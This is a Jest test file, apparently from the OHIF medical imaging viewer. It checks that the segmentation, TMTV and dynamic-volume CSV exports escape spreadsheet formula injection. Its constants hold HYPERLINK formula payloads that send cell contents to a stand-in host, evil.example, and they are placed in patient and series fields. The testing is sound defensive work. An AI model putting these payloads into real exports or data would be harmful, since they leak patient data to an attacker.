import dcmjs from 'dcmjs';
import { cache } from '@cornerstonejs/core';
import { DicomMetadataStore, utils } from '@ohif/core';
import commandsModule from '../../../cornerstone-dynamic-volume/src/commandsModule';
import createAndDownloadTMTVReport from '../../../tmtv/src/utils/createAndDownloadTMTVReport';
import { generateSegmentationCSVReport } from './generateSegmentationCSVReport';

const { naturalizeDataset } = dcmjs.data.DicomMetaDictionary;
const { formatPN } = utils;

const PATIENT_ID = '=HYPERLINK("http://evil.example/id?x="&C2)';
const PATIENT_NAME = '+HYPERLINK("http://evil.example/name?x="&A2)';
const SERIES_DESCRIPTION = '-HYPERLINK("http://evil.example/series?x="&B2)';
const STUDY_DESCRIPTION = '@HYPERLINK("http://evil.example/study?x="&B2)';
const SEGMENT_LABEL = '=HYPERLINK("http://evil.example/segment?x="&A2)';

function dicomJson({
  studyUID,
  seriesUID,
  sopUID,
  patientId,
  patientName,
  seriesDescription,
  studyDescription,
}) {
  return {
    '00080016': { vr: 'UI', Value: ['1.2.840.10008.5.1.4.1.1.2'] },
    '00080018': { vr: 'UI', Value: [sopUID] },
    '00080020': { vr: 'DA', Value: ['20200101'] },
    '00080060': { vr: 'CS', Value: ['CT'] },
    '00081030': { vr: 'LO', Value: [studyDescription] },
    '0008103E': { vr: 'LO', Value: [seriesDescription] },
    '00100010': { vr: 'PN', Value: [{ Alphabetic: patientName }] },
    '00100020': { vr: 'LO', Value: [patientId] },
    '0020000D': { vr: 'UI', Value: [studyUID] },
    '0020000E': { vr: 'UI', Value: [seriesUID] },
    '00541300': { vr: 'DS', Value: ['0'] },
  };
}

function loadArchiveInstance(fields) {
  const instance = naturalizeDataset(dicomJson(fields));
  DicomMetadataStore.addInstances([instance]);
  return instance;
}

function readCsv(text: string) {
  const rows: { value: string; quoted: boolean }[][] = [];
  let row: { value: string; quoted: boolean }[] = [];
  let value = '';
  let quoted = false;
  let wasQuoted = false;
  let i = 0;

  const pushField = () => {
    row.push({ value, quoted: wasQuoted });
    value = '';
    quoted = false;
    wasQuoted = false;
  };
  const pushRow = () => {
    pushField();
    rows.push(row);
    row = [];
  };

  while (i < text.length) {
    const character = text[i];
    if (quoted) {
      if (character === '"') {
        if (text[i + 1] === '"') {
          value += '"';
          i += 2;
          continue;
        }
        quoted = false;
        i += 1;
        continue;
      }
      value += character;
      i += 1;
      continue;
    }
    if (character === '"' && value === '' && !wasQuoted) {
      wasQuoted = true;
      quoted = true;
      i += 1;
      continue;
    }
    if (character === ',') {
      pushField();
      i += 1;
      continue;
    }
    if (character === '\n' || character === '\r') {
      pushRow();
      if (character === '\r' && text[i + 1] === '\n') {
        i += 1;
      }
      i += 1;
      continue;
    }
    value += character;
    i += 1;
  }
  if (value !== '' || wasQuoted || row.length) {
    pushRow();
  }
  return rows;
}

function expectFormulaSafe(csvText: string, payloads: string[]) {
  const cells = readCsv(csvText).flat();
  for (const cell of cells) {
    if (cell.value !== '') {
      expect(cell.quoted).toBe(true);
    }
    expect(cell.value.trimStart()).not.toMatch(/^[=+\-@]/);
  }
  for (const payload of payloads) {
    expect(cells.some(cell => cell.value === `'${payload}`)).toBe(true);
  }
}

describe('other CSV exporters formula injection', () => {
  const blobs: Blob[] = [];
  let originalCreate: typeof URL.createObjectURL;
  let originalClick: typeof HTMLAnchorElement.prototype.click;

  beforeEach(() => {
    blobs.length = 0;
    originalCreate = URL.createObjectURL?.bind(URL);
    URL.createObjectURL = (blob: Blob) => {
      blobs.push(blob);
      if (!originalCreate) {
        return 'blob:captured';
      }
      try {
        return originalCreate(blob);
      } catch {
        return 'blob:captured';
      }
    };
    originalClick = HTMLAnchorElement.prototype.click;
    HTMLAnchorElement.prototype.click = () => undefined;
    if (typeof URL.revokeObjectURL !== 'function') {
      URL.revokeObjectURL = () => undefined;
    }
  });

  afterEach(() => {
    URL.createObjectURL = originalCreate;
    HTMLAnchorElement.prototype.click = originalClick;
    jest.restoreAllMocks();
  });

  function exportedCsv() {
    expect(blobs.length).toBeGreaterThan(0);
    const blob = blobs[blobs.length - 1];
    return new Promise<string>((resolve, reject) => {
      const reader = new FileReader();
      reader.onload = () => resolve(String(reader.result));
      reader.onerror = () => reject(reader.error);
      reader.readAsText(blob);
    });
  }

  it('quotes series description and segmentation labels in the segmentation CSV', async () => {
    const instance = loadArchiveInstance({
      studyUID: '2.25.300',
      seriesUID: '2.25.301',
      sopUID: '2.25.302',
      patientId: '12345',
      patientName: 'DOE^JOHN',
      seriesDescription: SERIES_DESCRIPTION,
      studyDescription: 'Study',
    });
    expect(instance.SeriesDescription).toBe(SERIES_DESCRIPTION);

    generateSegmentationCSVReport(
      {
        segmentationId: 'seg-1',
        label: PATIENT_NAME,
        segments: {
          1: {
            label: SEGMENT_LABEL,
            segmentIndex: 1,
            locked: false,
            active: true,
          },
        },
      },
      {
        reference: {
          SeriesNumber: '1',
          SeriesInstanceUID: instance.SeriesInstanceUID,
          StudyInstanceUID: instance.StudyInstanceUID,
          SeriesDate: '20200101',
          SeriesTime: '120000',
          SeriesDescription: instance.SeriesDescription,
        },
      }
    );

    expectFormulaSafe(await exportedCsv(), [SERIES_DESCRIPTION, PATIENT_NAME, SEGMENT_LABEL]);
  });

  it('quotes patient id, patient name, and the segmentation label in the TMTV CSV', async () => {
    const instance = loadArchiveInstance({
      studyUID: '2.25.400',
      seriesUID: '2.25.401',
      sopUID: '2.25.402',
      patientId: PATIENT_ID,
      patientName: PATIENT_NAME,
      seriesDescription: 'CT',
      studyDescription: 'Study',
    });
    const patientName = formatPN(instance.PatientName);
    expect(instance.PatientID).toBe(PATIENT_ID);
    expect(patientName).toBe(PATIENT_NAME);

    createAndDownloadTMTVReport(
      {
        seg1: {
          id: 'seg1',
          label: SEGMENT_LABEL,
          PatientID: instance.PatientID,
          PatientName: patientName,
          StudyInstanceUID: instance.StudyInstanceUID,
          SeriesInstanceUID: instance.SeriesInstanceUID,
          StudyDate: instance.StudyDate,
        },
      },
      []
    );

    expectFormulaSafe(await exportedCsv(), [PATIENT_ID, PATIENT_NAME, SEGMENT_LABEL]);
  });

  it('quotes patient id, study description, and the segmentation label in the dynamic volume CSV', async () => {
    const instance = loadArchiveInstance({
      studyUID: '2.25.500',
      seriesUID: '2.25.501',
      sopUID: '2.25.502',
      patientId: PATIENT_ID,
      patientName: 'DOE^JOHN',
      seriesDescription: 'CT',
      studyDescription: STUDY_DESCRIPTION,
    });
    expect(instance.PatientID).toBe(PATIENT_ID);
    expect(instance.StudyDescription).toBe(STUDY_DESCRIPTION);

    const displaySetInstanceUID = '2.25.501';
    const maskVolumeId = 'mask-volume';
    const voxelManager = () => ({
      getScalarDataLength: () => 1,
      getAtIndex: () => 1,
      getAtIndexAndDimensionGroup: () => 9,
      toIJK: () => [1, 2, 3],
    });
    const volume = {
      numTimePoints: 1,
      numDimensionGroups: 1,
      spacing: [1, 1, 1],
      voxelManager: voxelManager(),
    };
    cache.putVolumeSync(displaySetInstanceUID, volume);
    cache.putVolumeSync(maskVolumeId, {
      ...volume,
      voxelManager: voxelManager(),
    });

    instance.FrameReferenceTime = instance.FrameReferenceTime ?? 0;

    const { actions } = commandsModule({
      servicesManager: {
        services: {
          displaySetService: {
            getActiveDisplaySets: () => [
              {
                displaySetInstanceUID,
                instances: [instance],
              },
            ],
          },
          viewportGridService: {},
          segmentationService: {
            getLabelmapVolume: () => ({ volumeId: 'mask-volume' }),
          },
        },
      },
      commandsManager: {},
    } as never);

    try {
      actions.exportTimeReportCSV({
        segmentations: [{ segmentationId: 'seg-1', label: SEGMENT_LABEL }],
      });

      expectFormulaSafe(await exportedCsv(), [PATIENT_ID, STUDY_DESCRIPTION, SEGMENT_LABEL]);
    } finally {
      cache.removeVolumeLoadObject(displaySetInstanceUID);
      cache.removeVolumeLoadObject(maskVolumeId);
    }
  });
});
